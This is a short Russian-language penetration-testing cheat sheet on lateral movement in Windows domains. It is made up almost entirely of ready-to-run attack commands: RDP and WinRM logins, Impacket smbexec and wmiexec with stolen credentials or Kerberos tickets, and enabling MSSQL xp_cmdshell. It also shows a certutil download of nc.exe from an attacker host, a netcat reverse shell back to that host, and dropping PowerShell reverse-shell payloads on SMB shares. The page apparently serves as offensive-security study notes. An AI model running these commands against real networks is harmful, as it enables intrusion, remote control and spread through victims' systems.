[← назад](README.md)

# Lateral Movement

## RDP
```bash
xfreerdp /v:<target> /u:<user> /p:'<password>'
```

## WinRM
```bash
evil-winrm -i <target> -u <user> -p '<password>'
```

## Impacket exec-семейство (с валидным Kerberos ticket, `-k -no-pass`)
```bash
export KRB5CCNAME=<ticket>.ccache
impacket-smbexec -k -no-pass <domain>/<user>@<target-fqdn>
impacket-wmiexec -k -no-pass <domain>/<user>@<target-fqdn>
```
С паролем напрямую (без Kerberos):
```bash
impacket-wmiexec <domain>/<user>:<password>@<target>
impacket-smbexec <domain>/<user>:<password>@<target>
```

## MSSQL → xp_cmdshell
```bash
impacket-mssqlclient -windows-auth -debug <domain>/<user>:<password>@<target>
# в консоли SQL:
enable_xp_cmdshell
xp_cmdshell whoami /priv
xp_cmdshell powershell -command "<reverse shell one-liner>"
```
Если reverse shell не отрабатывает с первого раза — поднять локальный HTTP
и дотянуть `nc.exe`:
```bash
cd /usr/share/windows-binaries
python -m http.server
```
```
xp_cmdshell certutil -urlcache -split -f http://<attacker-ip>:8000/nc.exe C:/Users/Public/nc.exe
xp_cmdshell C:/Users/Public/nc.exe -e cmd.exe <attacker-ip> <port>
```

## Файл-шары как канал для payload'ов (put/get)
```bash
smbclient -U <user> //<target>/<share>
# put Invoke-PowerShellTcp.ps1
# get system.txt
```
